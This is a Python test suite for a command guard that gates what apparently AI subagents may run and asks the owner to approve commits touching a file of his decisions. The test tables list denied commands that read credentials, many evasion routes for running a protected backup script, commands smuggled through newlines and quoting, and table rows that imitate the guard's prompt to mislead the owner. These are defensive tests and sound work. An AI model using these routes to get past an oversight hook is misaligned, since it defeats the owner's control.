    ("qa-verifier", "open https://example.com/?q=data", PROJECT, "deny"),
    ("qa-verifier", "git stash", PROJECT, "deny"),
    ("qa-verifier", "git stash --keep-index", PROJECT, "deny"),
    ("qa-verifier", "git stash list", PROJECT, None),
    ("security-reviewer", "security cms -D -i profile.mobileprovision", PROJECT, None),
    ("security-reviewer", "security find-generic-password -s x -w", PROJECT, "deny"),
    ("security-reviewer", "git credential fill", PROJECT, "deny"),
    # a checker never runs the studio backup (security-reviewer, 23 Nov 2026); reading it is fine
    ("security-reviewer", BACKUP + " claude-agents", PROJECT, "deny"),
    ("qa-verifier", BACKUP + " knowledge", PROJECT, "deny"),
    ("plan-critic", "/usr/bin/python3 -I /Library/SummerCloude/backup_push.py knowledge", PROJECT, "deny"),
    ("qa-verifier", "cd /Library/SummerCloude && /usr/bin/python3 backup_push.py knowledge", PROJECT, "deny"),
    ("qa-verifier", "cd /Library && python3 SummerCloude/../SummerCloude/backup_push.py knowledge", PROJECT, "deny"),
    ("qa-verifier", "bash -c '" + BACKUP + " knowledge'", PROJECT, "deny"),
    ("qa-verifier", "/Library/SummerCloude/backup_push.py knowledge", PROJECT, "deny"),
    ("qa-verifier", "nohup " + BACKUP + " knowledge", PROJECT, "deny"),
    ("qa-verifier", "ln -s /Library/SummerCloude/backup_push.py /private/tmp/zz-b.py", PROJECT, "deny"),
    ("qa-verifier", "python3 -c \"import runpy; runpy.run_path('/Library/SummerCloude/backup_push.py')\"", PROJECT, "deny"),
    ("qa-verifier", "shasum -a 256 /Library/SummerCloude/backup_push.py", PROJECT, None),
    ("qa-verifier", "ls -l /Library/SummerCloude/backup_push.py && sed -n 1,20p /Library/SummerCloude/backup_push.py", PROJECT, None),
    ("qa-verifier", "cmp /Library/SummerCloude/backup_push.py tools/backup_push.py", PROJECT, None),
    ("qa-verifier", "/usr/bin/python3 -I tools/test_backup_push.py", PROJECT, None),
    ("qa-verifier", "cd /Library/SummerCloude && python3 -m backup_push knowledge", PROJECT, "deny"),
    ("qa-verifier", "PYTHONPATH=/Library/SummerCloude python3 -m backup_push knowledge", PROJECT, "deny"),
    ("qa-verifier", "cd /Library/SummerCloude && python3 -c 'import backup_push'", PROJECT, "deny"),
    ("qa-verifier", "cd /Library/SummerCloude && python3 <<'X'\nimport backup_push\nX", PROJECT, "deny"),
    ("qa-verifier", "cp -s /Library/SummerCloude/backup_push.py /private/tmp/zz-b.py", PROJECT, "deny"),
    ("qa-verifier", "cp -sR /Library/SummerCloude /private/tmp/zz-b", PROJECT, "deny"),
    ("qa-verifier", "awk 'BEGIN{system(\"" + BACKUP + " knowledge\")}'", PROJECT, "deny"),
    ("qa-verifier", "git grep -O'" + BACKUP + " knowledge' x", PROJECT, "deny"),
    ("qa-verifier", "pushd /Library/SummerCloude; python3 backup_push.py knowledge", PROJECT, "deny"),
    ("qa-verifier", "find /Library/SummerCloude -name '*.py' -exec python3 -I '{}' knowledge ';'", PROJECT, "deny"),
    ("qa-verifier", "find /Library -name backup_push.py -exec python3 -I '{}' knowledge ';'", PROJECT, "deny"),
    ("qa-verifier", "echo /Library/SummerCloude/backup_push.py | xargs python3 -I", PROJECT, "deny"),
    ("qa-verifier", "echo '" + BACKUP + " knowledge' | sh", PROJECT, "deny"),
    ("qa-verifier", "python3 /Library/Summer*/back*.py knowledge", PROJECT, "deny"),
    ("qa-verifier", "python3 /library/summercloude/backup_push.py knowledge", PROJECT, "deny"),
    ("general-purpose", "diff <(" + BACKUP + " knowledge) /dev/null", PROJECT, "deny"),
    ("general-purpose", "/private/tmp/x/cat -I /Library/SummerCloude/backup_push.py", PROJECT, "deny"),
    ("general-purpose", "alias cat=python3; cat /Library/SummerCloude/backup_push.py", PROJECT, "deny"),
    ("general-purpose", "cat() { python3 \"$@\"; }; cat /Library/SummerCloude/backup_push.py", PROJECT, "deny"),
    ("general-purpose", "PATH=/private/tmp/x:$PATH cat /Library/SummerCloude/backup_push.py", PROJECT, "deny"),
    ("general-purpose", "ln -s /Library /private/tmp/zz-l; python3 /private/tmp/zz-l/SummerCloude/backup_push.py",
     PROJECT, "deny"),
    ("general-purpose", "cd /Library && python3 -c \"import runpy; runpy.run_path('SummerCloude/backup_push.py')\"",
     PROJECT, "deny"),
    ("general-purpose", "python3 -c \"import runpy; runpy.run_path('/Library//SummerCloude/backup_push.py')\"",
     PROJECT, "deny"),
    ("general-purpose", "/usr/bin/env -C /Library/SummerCloude python3 backup_push.py", PROJECT, "deny"),
    ("general-purpose", "pushd /Library; pushd SummerCloude; python3 backup_push.py", PROJECT, "deny"),
    ("general-purpose", "find /Library -name 'back*' -exec python3 {} knowledge ';'", PROJECT, "deny"),
    ("general-purpose", "echo '" + BACKUP + " knowledge' | at now", PROJECT, "deny"),
    ("qa-verifier", "touch /Users/you/Summercloude/Knowledge/zz; cat /x[b-a]/y", PROJECT, "deny"),
    ("qa-verifier", "cat <(touch /Users/you/Summercloude/Knowledge/zz)", PROJECT, "deny"),
    ("qa-verifier", "tee >(cat) /Users/you/Summercloude/Knowledge/zz", PROJECT, "deny"),
    ("qa-verifier", "pushd /private/tmp && popd && touch zz", PROJECT, "deny"),
    ("qa-verifier", "grep '<<EOF' a\nrm notes.md", PROJECT, "deny"),
    ("qa-verifier", "echo 'a <<E\n'; git push", "/private/tmp", "deny"),
    ("qa-verifier", "echo \"<<EOF\"\ngit add -A\nEOF", PROJECT, "deny"),
    ("qa-verifier", "bash -c $'echo hi\\nrm notes.md'", PROJECT, "deny"),
    ("qa-verifier", "bash -c $'echo hi\\ngit add -A'", PROJECT, "deny"),
    ("qa-verifier", "bash -c $'cd x\\C-jgit push'", PROJECT, "deny"),
    ("qa-verifier", "bash -c $'cd x\\cJgit push'", PROJECT, "deny"),
    ("qa-verifier", "CD /private/tmp; touch zz", PROJECT, "deny"),
    ("qa-verifier", "=cd /private/tmp; touch zz", PROJECT, "deny"),
    ("qa-verifier", "Pushd /private/tmp; touch zz", PROJECT, "deny"),
    ("qa-verifier", "/usr/bin/cd /private/tmp; touch zz", PROJECT, "deny"),
    ("qa-verifier", "command cd /private/tmp; touch zz", PROJECT, "deny"),
    ("qa-verifier", "env cd /private/tmp; touch zz", PROJECT, "deny"),
    ("qa-verifier", "diff <(cd /private/tmp && ls) <(ls); touch zz", PROJECT, "deny"),
    ("qa-verifier", "(cd /private/tmp && ls); touch zz", PROJECT, "deny"),
    ("qa-verifier", "pushd /private/tmp && touch zz", PROJECT, None),
    ("qa-verifier", "(cd /private/tmp && touch zz)", PROJECT, None),
    ("qa-verifier", "diff <(git show HEAD:a) <(git show HEAD:b)", PROJECT, None),
    ("qa-verifier", "/bin/cat /Library/SummerCloude/backup_push.py", PROJECT, None),
    ("general-purpose", BACKUP + " knowledge", PROJECT, "deny"),
    ("researcher", "cd /Library/SummerCloude && python3 -m backup_push knowledge", PROJECT, "deny"),
    ("general-purpose", "shasum -a 256 /Library/SummerCloude/backup_push.py", PROJECT, None),
    ("qa-verifier", "nl /Library/SummerCloude/backup_push.py | head -5", PROJECT, None),
    ("qa-verifier", "strings /Library/SummerCloude/backup_push.py | wc -l; readlink /Library/SummerCloude", PROJECT, None),
    ("qa-verifier", "grep -n github /Library/SummerCloude/backup_push.py tools/backup_push.py", PROJECT, None),
    ("general-purpose", "grep -rn backup_push features", PROJECT, None),
    (None, BACKUP + " claude-agents", PROJECT, None),
    ("cost-guard", "npx wrangler d1 info db --json", PROJECT, None),
    ("cost-guard", "npx wrangler d1 execute db --remote --command 'DELETE FROM t'", PROJECT, "deny"),
    ("cost-guard", "npx wrangler deploy", PROJECT, "deny"),
    ("plan-critic", "brew --prefix xcodegen", PROJECT, None),
    ("plan-critic", "brew install jq", PROJECT, "deny"),
    ("fact-checker", "curl -sG https://itunes.apple.com/lookup --data-urlencode 'id=1'", PROJECT, None),
    ("fact-checker", "echo \"$(c 'it'\"'\"'s')\" && echo release", PROJECT, "deny"),
    # the fence is for checkers only
    ("general-purpose", "echo x > notes.md", PROJECT, None),
    (None, "sed -i '' 's/a/b/' src/app.js", PROJECT, None),
]


def checker_cases():
    out = []
    for agent, cmd, cwd, want in CHECKER:
        got, reason = run(bash(cmd, cwd=cwd, agent=agent))
        out.append((f"{agent}: {cmd[:60]}", got == want, want, got, reason))
    return out


LIST = """# What Owner decided

## App Store (the submission check reads this table)

| Item | Language | Exact value | Owner's words | Date |
|---|---|---|---|---|
| name | all | Easy Keyboard: AI Voice Typing | "AI stays in the name" | 2026-11-24 |
| subtitle | en | Dictation to Text | "yes, that one" | 2026-11-24 |
| app price | — | Free | "free to start" | 2026-11-24 |

## Other decisions

| Item | Decision | Owner's words | Date |
|---|---|---|---|
| icon | a blue microphone | "the blue one" | 2026-11-20 |
"""
RIGHT, WRONG = "Easy Keyboard: AI Voice Typing", "Easy Keyboard: Voice Typing"


def decided_cases():
    """Commits that touch features/DECIDED.md: a line changed, gone or new waits for Owner."""
    out = []

    def case(name, change, cmd, want, shows=(), first=None, where=None, hides=()):
        d = os.path.realpath(tempfile.mkdtemp(prefix="studio-guard-test-"))
        try:
            def g(*a):
                subprocess.run(["/usr/bin/git", "-C", d, "-c", "user.name=t", "-c", "user.email=t@example.invalid", *a],
                               check=True, capture_output=True)
            g("init", "-q", "-b", "main")
            os.makedirs(os.path.join(d, "features"))
            open(os.path.join(d, "a.txt"), "w").write("a\n")
            if first is not False:
                open(os.path.join(d, "features", "DECIDED.md"), "w", encoding="utf-8").write(first or LIST)
            g("add", "-A")
            g("commit", "-q", "-m", "first")
            change(d, g)
            if "{e}" in cmd:
                e = os.path.join(d, "elsewhere")
                subprocess.run(["/usr/bin/git", "init", "-q", e], check=True, capture_output=True)
                if "{e}/features" in cmd:
                    os.makedirs(os.path.join(e, "features"))
                    open(os.path.join(e, "features", "DECIDED.md"), "w", encoding="utf-8").write(LIST)
                cmd = cmd.replace("{e}", e)
            got, reason = run(bash(cmd.replace("{d}", d), cwd=d if where is None else where))
            ok = got == want and all(s in reason for s in shows) and not any(s in reason for s in hides)
            out.append((f"decided: {name}", ok, want, got, reason))
        finally:
            shutil.rmtree(d, ignore_errors=True)

    def path(d):
        return os.path.join(d, "features", "DECIDED.md")

    def edit(old, new, stage=True):
        def f(d, g):
            s = open(path(d), encoding="utf-8").read()
            assert old in s, old
            open(path(d), "w", encoding="utf-8").write(s.replace(old, new))
            if stage:
                g("add", "-A")
        return f

    def append(text, remove=""):
        def f(d, g):
            s = open(path(d), encoding="utf-8").read().replace(remove, "")
            open(path(d), "w", encoding="utf-8").write(s + text)
            g("add", "-A")
        return f

    def nothing(d, g):
        open(os.path.join(d, "a.txt"), "w").write("b\n")
        g("add", "a.txt")

    def rename_case(d, g):
        g("mv", "features/DECIDED.md", "features/x.md")
        g("mv", "features/x.md", "features/decided.md")
        g("commit", "-q", "-m", "case")
        edit(RIGHT, WRONG)(d, g)

    def merged(d, g):
        g("checkout", "-q", "-b", "other")
        edit(RIGHT, WRONG)(d, g)
        g("commit", "-q", "-m", "other")
        g("checkout", "-q", "main")
        g("merge", "-q", "--no-ff", "--no-commit", "other")
    bullets = "# Notes\n\n" + "".join(f"- b{i}\n" for i in range(12)) + "\n"
    name_row = f'| name | all | {RIGHT} | "AI stays in the name" | 2026-11-24 |\n'
    both = (RIGHT, WRONG)
    case("a changed name, committed after if", edit(RIGHT, WRONG, False), "if git commit -am x; then :; fi", "ask", both)
    case("a changed name, committed by until", edit(RIGHT, WRONG, False), "until git commit -am x; do sleep 1; done", "ask", both)
    case("a changed name, staged: the line comes first in the prompt", edit(RIGHT, WRONG), "git commit -m x", "ask",
         (f'Studio guard: this commit changes or adds to what Owner decided (features/DECIDED.md): "name" (all): "{RIGHT}" → "{WRONG}"',),
         hides=("pushed",))
    case("… by -am", edit(RIGHT, WRONG, False), "git commit -am x", "ask", both)
    case("… by a path", edit(RIGHT, WRONG, False), "git commit -m x features/DECIDED.md", "ask", both)
    case("… by add and commit", edit(RIGHT, WRONG, False), "git add -A && git commit -m x", "ask", both)
    case("… by add of the file and a heredoc message", edit(RIGHT, WRONG, False),
         "git add features/DECIDED.md && git commit -m \"$(cat <<'EOF'\nChange the name\nEOF\n)\"", "ask", both)
    case("… by --amend", edit(RIGHT, WRONG), "git commit --amend --no-edit", "ask", both)
    case("… with git -C from another folder", edit(RIGHT, WRONG), "git -C {d} commit -m x", "ask", both, where=EX)
    case("… after a cd", edit(RIGHT, WRONG), "cd {d} && git commit -m x", "ask", both, where=EX)
    case("… from a folder inside", edit(RIGHT, WRONG), "cd {d}/features && git commit -m x", "ask", both, where=EX)
    case("… where the cd fails", edit(RIGHT, WRONG), "cd nope; git commit -m x", "ask", both)
    case("… after a cd elsewhere that may not last", edit(RIGHT, WRONG), "(cd /private/tmp && ls); git commit -m x", "ask", both)
    case("… with a push in the same command", edit(RIGHT, WRONG), "git commit -m x && git push", "ask",
         (RIGHT, WRONG, "pushed"))
    case("… in a list named in other letters", rename_case, "git commit -m x", "ask", both)
    case("a removed line", edit(name_row, ""), "git commit -m x", "ask", (RIGHT, "removed"))
    case("his words changed", edit("AI stays in the name", "drop AI"), "git commit -m x", "ask",
         ("AI stays in the name", "drop AI"))
    case("a changed decision of another kind", edit("a blue microphone", "a red one"), "git commit -m x", "ask",
         ("a blue microphone", "a red one"))
    case("a line moved, and another put in its place",
         append(name_row + f'| name | all | {WRONG} | "x" | 2026-11-24 |\n', remove=name_row), "git commit -m x", "ask", both)
    case("a decision written as a bullet, changed", edit("- The free words: 1,000", "- The free words: 500"),
         "git commit -m x", "ask", ("The free words: 1,000",), first=LIST + "\n- The free words: 1,000\n")
    case("a second line for another decision", append('| icon | a red one | "x" | 2026-11-24 |\n'), "git commit -m x", "ask",
         ("a blue microphone", "a red one"))
    case("… by add of its folder", edit(RIGHT, WRONG, False), "git add features && git commit -m x", "ask", both)
    case("… by add -u", edit(RIGHT, WRONG, False), "git add -u && git commit -m x", "ask", both)
    case("… by add of a pattern", edit(RIGHT, WRONG, False), "git add '*.md' && git commit -m x", "ask", both)
    case("… by -o and its path", edit(RIGHT, WRONG, False), "git commit -o features/DECIDED.md -m x", "ask", both)
    case("a merge stopped before its commit", merged, "git commit -m x", "ask", both)
    case("a second line for the name",
         edit("| subtitle | en |", f'| name | all | {WRONG} | "x" | 2026-11-24 |\n| subtitle | en |'),
         "git commit -m x", "ask", both)
    case("a line for a language 'all' already covers",
         edit("| subtitle | en |", f'| name | de-DE | {WRONG} | "x" | 2026-11-24 |\n| subtitle | en |'),
         "git commit -m x", "ask", both)
    case("a line for en-US beside en", edit("| app price |", '| subtitle | en-US | Other | "x" | 2026-11-24 |\n| app price |'),
         "git commit -m x", "ask", ("Dictation to Text", "Other"))
    case("the list deleted", lambda d, g: g("rm", "-q", "features/DECIDED.md"), "git commit -m x", "ask", (RIGHT, "removed"))
    case("the list deleted on disk, by -a", lambda d, g: os.unlink(path(d)), "git commit -am x", "ask", (RIGHT, "removed"))
    case("the list renamed", lambda d, g: g("mv", "features/DECIDED.md", "features/OLD.md"), "git commit -m x", "ask",
         (RIGHT, "removed"))
    case("a direction mark is not shown raw", edit(RIGHT, "Easy\u202eKeyboard"), "git commit -m x", "ask", (RIGHT,),
         hides=("\u202e",))
    case("eight removed lines, all shown",
         lambda d, g: (open(path(d), "w", encoding="utf-8").write(LIST), g("add", "-A")), "git commit -m x", "ask",
         ("thing 0", "thing 7"), first=LIST + "".join(f'| thing {i} | yes {i} | "ok" | 2026-11-20 |\n' for i in range(8)))
    # a new line, or a new list (25 Nov 2026, "Yes, ask me")
    new_price = edit("\n## Other", '| purchase price com.a.b | — | US$8.99 | "eight dollars 99" | 2026-11-24 |\n\n## Other')
    price_shown = ("a new line, \"purchase price com.a.b\"", "US$8.99", "eight dollars 99")
    case("a new line", new_price, "git commit -m x", "ask", price_shown)
    case("a new line, on disk, by add and commit",
         edit("\n## Other", '| purchase price com.a.b | — | US$8.99 | "eight dollars 99" | 2026-11-24 |\n\n## Other', False),
         "git add features/DECIDED.md && git commit -m x", "ask", price_shown)
    case("a new line not in this commit",
         edit("\n## Other", '| purchase price com.a.b | — | US$8.99 | "x" | 2026-11-24 |\n\n## Other', False),
         "git add a.txt && git commit -m x", None)
    case("a new decision of another kind", append('| sound | none | "no sound" | 2026-11-24 |\n'), "git commit -m x", "ask",
         ("a new line, \"sound\"", '"none"', "no sound"))
    case("a subtitle in a language not listed",
         edit("| app price |", '| subtitle | de-DE | Diktat | "x" | 2026-11-24 |\n| app price |'), "git commit -m x", "ask",
         ("a new line, \"subtitle\" (de-DE)", "Diktat"))
    case("a new bullet", append("\n- Owner said the price may go up\n"), "git commit -m x", "ask", ("the price may go up",))
    case("a new heading that says something", append("\n## Owner dropped the icon\n"), "git commit -m x", "ask",
         ("Owner dropped the icon",))
    case("a row whose item is 'Item'", append('| Item | price is now US$5 | "ok" | 2026-11-24 |\n'), "git commit -m x", "ask",
         ("price is now US$5",))
    case("a row of dashes that isn't a table's line", append('| --- | price is now US$5 | "ok" | 2026-11-24 |\n'),
         "git commit -m x", "ask", ("price is now US$5",))
    case("a change comes before a new line", lambda d, g: (edit("a blue microphone", "a red one")(d, g), new_price(d, g)),
         "git commit -m x", "ask", ("a red one",) + price_shown)
    key_like = "AK" + "IA" + "ABCDEFGHIJKLMN" + "OP"
    case("a new line shaped like a secret isn't shown", append(f"- note {key_like}\n"), "git commit -m x", "deny", hides=(key_like,))
    case("a standard section added, with no line", append("\n## Other decisions\n\n| Item | Decision | Owner's words | Date |\n"
                                                          "|---|---|---|---|\n"), "git commit -m x", None,
         first=LIST[:LIST.index("## Other")])

    def fresh(text=LIST, at="features/DECIDED.md", stage=False):
        def f(d, g):
            p = os.path.join(d, at)
            os.makedirs(os.path.dirname(p), exist_ok=True)
            open(p, "w", encoding="utf-8").write(text)
            if stage:
                g("add", "-A")
        return f

    def unborn(d, g):
        fresh(stage=True)(d, g)
        g("update-ref", "-d", "HEAD")

    def ignored(d, g):
        open(os.path.join(d, ".gitignore"), "w").write("features/\n")
        fresh()(d, g)

    def other_has_it(d, g):
        g("checkout", "-q", "-b", "other")
        fresh(stage=True)(d, g)
        g("commit", "-q", "-m", "other")
        g("checkout", "-q", "main")
    all_new = ("a new list", RIGHT, "AI stays in the name", "Free", "a blue microphone")
    case("a new list", fresh(), "git add -A && git commit -m x", "ask", all_new, first=False)
    case("a new list, staged before", fresh(stage=True), "git commit -m x", "ask", all_new, first=False)
    for cmd in ("git add features/DECIDED.md && git commit -m x", "git add features && git commit -m x",
                "git add . && git commit -qm x", "cd features && git add -A && git commit -m x",
                "cd features && git add DECIDED.md && git commit -m x", "git add -N . && git commit -am x",
                "git add a.txt $MORE && git commit -m x", "git -C {d} add -A && git -C {d} commit -m x"):
        case(f"a new list by: {cmd}", fresh(), cmd, "ask", all_new, first=False)
    case("a new list in the first commit", unborn, "git commit -m x", "ask", all_new, first=False)
    case("a new list in the first commit, unstaged", lambda d, g: (fresh()(d, g), g("update-ref", "-d", "HEAD")),
         "git add -A && git commit -m x", "ask", all_new, first=False)
    case("a new list in other letters", fresh(at="Features/decided.md"), "git add -A && git commit -m x", "ask", all_new, first=False)
    case("a new list in a folder inside", fresh(at="app/features/DECIDED.md"), "git add -A && git commit -m x", "ask", all_new,
         first=False)
    case("a new list with no line yet", fresh("# What Owner decided\n"), "git add -A && git commit -m x", "ask", ("a new list",),
         first=False)
    case("a second list beside the first", fresh(at="app/features/DECIDED.md"), "git add -A && git commit -m x", "ask", all_new)
    case("a new list git ignores, forced", ignored, "git add -f features/DECIDED.md && git commit -m x", "ask", all_new, first=False)
    case("a new list git ignores, its folder forced", ignored, "git add -f features && git commit -m x", "ask", all_new, first=False)
    case("a new list git ignores", ignored, "git add -A && git commit -m x", None, first=False)
    case("a new list not in this commit", fresh(), "git add a.txt && git commit -m x", None, first=False)
    case("a new list on disk, the index committed", fresh(), "git commit --allow-empty -m x", None, first=False)
    case("a new list on disk, -am takes only tracked files", fresh(), "git commit -am x", None, first=False)
    case("a new list from another branch, a merge stopped before its commit",
         lambda d, g: (other_has_it(d, g), g("merge", "-q", "--no-ff", "--no-commit", "other")), "git commit -m x", "ask", all_new,
         first=False)
    case("a new list from another branch, squashed", lambda d, g: (other_has_it(d, g), g("merge", "-q", "--squash", "other")),
         "git commit -m x", "ask", all_new, first=False)
    case("a file of that name outside features", fresh(at="docs/DECIDED.md"), "git add -A && git commit -m x", None, first=False)
    # a new list written and committed in one command can't be shown to him
    for what, cmd in (("a redirect", "printf x > features/DECIDED.md && git add -A && git commit -m x"),
                      ("a redirect after cd", "cd features && printf x > DECIDED.md && git add -A && git commit -m x"),
                      ("a heredoc", "cat > features/DECIDED.md <<'EOF'\nx\nEOF\ngit add features && git commit -m x"),
                      ("tee", "printf x | tee features/DECIDED.md; git add -A && git commit -m x"),
                      ("cp", "cp a.txt features/DECIDED.md && git add -A && git commit -m x"),
                      ("cp into the folder", "cp ../DECIDED.md features/ && git add -A && git commit -m x"),
                      ("cp of a folder that has it", "cp -R {e}/features . && git add -A && git commit -m x"),
                      ("mv", "mv a.txt features/decided.md && git add -A && git commit -m x"),
                      ("git mv", "git mv a.txt features/DECIDED.md && git commit -m x"),
                      ("a script told its name", "python3 gen.py features/DECIDED.md && git add -A && git commit -m x"),
                      ("a python heredoc", "python3 - <<'EOF'\nopen('features/DECIDED.md','w').write('x')\nEOF\ngit add -A && git commit -m x"),
                      ("node code", "node -e \"require('fs').writeFileSync('features/DECIDED.md','x')\" && git add -A && git commit -m x"),
                      ("git checkout of it", "git checkout other -- features/DECIDED.md && git commit -m x")):
        case(f"a new list written and committed in one command ({what})", lambda d, g: os.makedirs(
            os.path.join(d, "features"), exist_ok=True), cmd, "deny", ("features/DECIDED.md",), first=False)
    case("a new list on disk, and a script in the same command", fresh(), "python3 ren.py && git add -A && git commit -m x", "deny",
         ("features/DECIDED.md",), first=False)
    # security-reviewer, 25 Nov 2026
    def linked(text):
        def f(d, g):
            os.makedirs(os.path.join(d, "features"), exist_ok=True)
            if os.path.lexists(path(d)):
                os.unlink(path(d))
            os.symlink(text, path(d))
        return f
    case("a new list in a link", linked(LIST[:900]), "git add -A && git commit -m x", "ask", ("a new list", RIGHT), first=False)
    case("the list put behind a link", lambda d, g: (os.rename(path(d), os.path.join(d, "copy.md")), linked("../copy.md")(d, g)),
         "git add -A && git commit -m x", "ask", (RIGHT,))

    def replaced(d, g):
        edit(RIGHT, WRONG)(d, g)
        rev = lambda what: subprocess.run(["/usr/bin/git", "-C", d, "rev-parse", what], capture_output=True, text=True).stdout.strip()
        g("replace", rev(":0:features/DECIDED.md"), rev("HEAD:features/DECIDED.md"))
    case("a change hidden by git replace", replaced, "git commit -m x", "ask", both)
    for how in ("--assume-unchanged", "--skip-worktree"):
        case(f"a change in a list marked {how}", lambda d, g, how=how: (g("update-index", how, "features/DECIDED.md"),
             edit(RIGHT, WRONG, False)(d, g)), "git commit -m x features/DECIDED.md", "ask", both)
    for cmd in ("git add -f -A && git commit -m x", "git add -fA && git commit -m x", "git add --forc features/DECIDED.md && git commit -m x",
                "git add -f \"$(echo features)\" && git commit -m x", "git add -f --pathspec-from-file=l.txt && git commit -m x",
                "rm .gitignore && git add -A && git commit -m x", "echo > .gitignore && git add -A && git commit -m x",
                "mv .gitignore o && git add -A && git commit -m x", "echo '!features/' >> .gitignore; git add -A; git commit -m x"):
        case(f"a new list git ignored: {cmd}", ignored, cmd, "ask", all_new, first=False)

    def embedded(d, g):
        fresh()(d, g)
        subprocess.run(["/usr/bin/git", "init", "-q", os.path.join(d, "features")], check=True, capture_output=True)
    case("a new list in a repository inside, opened up", embedded, "rm -rf features/.git && git add -A && git commit -m x", "ask",
         all_new, first=False)
    for cmd in ("cp -R {e}/* . && git add -A && git commit -m x", "cp -R {e}/features/ features && git add -A && git commit -m x",
                "rsync -a {e}/ ./ && git add -A && git commit -m x", "tar -C {e} -cf - . | tar xf - && git add -A && git commit -m x",
                "mkdir -p features && cp {e}/features/* features/ && git add -A && git commit -m x",
                "mkdir -p features; for f in {e}/features/*; do cp \"$f\" features/; done; git add -A && git commit -m x",
                "install {e}/features/DECIDED.md features/ && git add features && git commit -m x",
                "cp -R {e}/. . && git add -A && git commit -m x", "ditto {e} . && git add -A && git commit -m x",
                "mkdir -p sub/features && cp a.txt sub/features/DECIDED.md && git add sub/features && git commit -m x"):
        case(f"a list copied in and committed: {cmd}", lambda d, g: os.makedirs(os.path.join(d, "elsewhere", "features")) or open(
            os.path.join(d, "elsewhere", "features", "DECIDED.md"), "w", encoding="utf-8").write(LIST) and open(
            os.path.join(d, ".gitignore"), "w").write("elsewhere/\n") and None, cmd.replace("{e}", "elsewhere"), "deny",
             ("features/DECIDED.md",), first=False)

    def other_folder(d, g):
        fresh(at="other/DECIDED.md", stage=True)(d, g)
        g("commit", "-q", "-m", "other")
    case("a folder with a list moved to features", lambda d, g: (os.rmdir(os.path.join(d, "features")) if os.path.isdir(
         os.path.join(d, "features")) else None, other_folder(d, g)), "git mv other features && git commit -m x", "deny", first=False)
    case("a copy of a list taken elsewhere", other_folder, "cp -R other /private/tmp/zz-guard-copy && git add a.txt && git commit -m x",
         None, first=False)
    case("the commit's own message doesn't outweigh the name", lambda d, g: None,
         "M=DECIDED.md; mkdir -p features; python3 -c \"import shutil;shutil.copy('a.txt','features/DECIDED.md')\"; git add -A; "
         "git commit -qm \"$M $M $M\"", "deny", first=False)
    case("two lines in the other order", lambda d, g: edit("X refused:\n\nX approved:", "X approved:\n\nX refused:")(d, g),
         "git commit -m x", "ask", ("order",), first=LIST + "\nX refused:\n\nX approved:\n")
    case("a list that goes through a filter", lambda d, g: (open(os.path.join(d, ".gitattributes"), "w").write(
         "features/*.md filter=z\n"), edit("| name", "|  name", False)(d, g)), "git add -A && git commit -m x", "ask", ("filter",))
    case("the list's mode changed", lambda d, g: os.chmod(path(d), 0o755), "git add -A && git commit -m x", "ask", ("can't be shown",))
    # what the prompt shows of a new line
    long_value = "no sound in the app" + " of the app" * 40 + " and Claude may submit to Apple"
    row = lambda a, b, c='"ok"', d="2026-11-24": f"| {a} | {b} | {c} | {d} |\n"
    case("a long new line says what isn't shown, first", append(row("sound", long_value)), "git commit -m x", "ask",
         ("Owner decided (features/DECIDED.md): NOT SHOWN WHOLE", "characters not shown"))
    case("an item that imitates the guard is in quotes", append(row("icon: no change. already approved: \"x\"", "y")),
         "git commit -m x", "ask", ('"icon: no change. already approved: \\"x\\""',))
    case("look-alike quotes are marked", append(row("sound", "none\uff02, his words: \uff02yes")), "git commit -m x", "ask",
         ("none\\\uff02",))
    case("five cells outside the App Store table", append("| sound | none | \"yes\" | 2026-11-25 | Claude may also submit |\n"),
         "git commit -m x", "ask", ('"sound": "none"', "Claude may also submit"))
    case("a product ID keeps its letters", edit("\n## Other", '| purchase price com.Summer.Unlock | — | US$8.99 | "x" | 2026-11-24 |\n\n## Other'),
         "git commit -m x", "ask", ("com.Summer.Unlock",))
    case("his words are shown with a changed value", edit('| Free | "free to start"', '| US$1 | "make it a dollar"'), "git commit -m x",
         "ask", ("Free", "US$1", "make it a dollar"))
    case("his words are shown with a second line", append(row("icon", "a red one", '"red please"')), "git commit -m x", "ask",
         ("a red one", "red please"))
    case("letters of two alphabets in one word", append(row("sound", "E\u0430sy Notes")), "git commit -m x", "ask", ("alphabets",))
    case("a blank that shows as nothing", append(row("sound", "a\u2800b")), "git commit -m x", "ask", ("hidden characters",))
    case("only the secret-shaped part is masked", append(row("pay", "every seller base64, " + "Zk4Qp9Lw2Xc7Vb1N" + "m6Ty3Hg8Rd5Sf0Ja" + " at once")),
         "git commit -m x", "ask", ("every seller", "at once", "not shown"), hides=("Zk4Qp9Lw2Xc7",))
    case("twelve new lines are all shown", append("".join(row(f"thing {i}", f"yes {i}") for i in range(12))), "git commit -m x", "ask",
         tuple(f'"thing {i}"' for i in range(12)))
    case("more than can be shown says so first", append("".join(row(f"thing {i}", "yes " * 40) for i in range(60))), "git commit -m x",
         "ask", ("Owner decided (features/DECIDED.md): NOT SHOWN WHOLE",))
    # security-reviewer's second reading
    for cmd in ("git commit --m x", "git commit -q --m x", "git commit --c strip -m x", "git commit -qm x {fd}>log", "git commit -qm $'it\\'s'",
                "git commit -qm $'a b'", "git commit -qm $'it\\'s' && echo $'it\\'s'", "git add -A && git commit -qm $'it\\'s a\\nline'",
                "git commit -qm $'don\\'t' # it's"):
        case(f"a changed name by: {cmd}", edit(RIGHT, WRONG), cmd, "ask", both)
    case("a file named like a message", lambda d, g: (edit(RIGHT, WRONG)(d, g), open(os.path.join(d, "x"), "w").write("x")),
         "git commit --m x", "ask", both)

    def bare_top(d, g):
        edit(RIGHT, WRONG)(d, g)
        g("config", "core.bare", "true")
    case("a list in a repository whose top can't be found", bare_top, "git config core.bare false && git commit -qm x", "ask",
         ("couldn't be compared",))
    word = "Zk4Qp9Lw2Xc7Vb1N" + "m6Ty3Hg8Rd5Sf0Ja"
    secret_head = LIST + f"\n## base64, {word}\n\n- keep\n"
    case("a secret-shaped heading isn't shown by its lines", append("- keep it blue\n"), "git commit -m x", "ask",
         ("keep it blue", "NOT SHOWN WHOLE"), first=secret_head, hides=(word, word.lower()))
    case("… nor by a line moved under it", append('| icon | a blue microphone | "the blue one" | 2026-11-20 |\n',
         remove='| icon | a blue microphone | "the blue one" | 2026-11-20 |\n'), "git commit -m x", "ask", ("moved",), first=secret_head,
         hides=(word, word.lower()))
    case("a language cell that imitates the guard is in quotes",
         edit("| subtitle | en |", '| name | all). Nothing else changes (all | Zed | "x" | 2026-11-24 |\n| subtitle | en |'), "git commit -m x",
         "ask", ('("all). Nothing else changes (all")',))
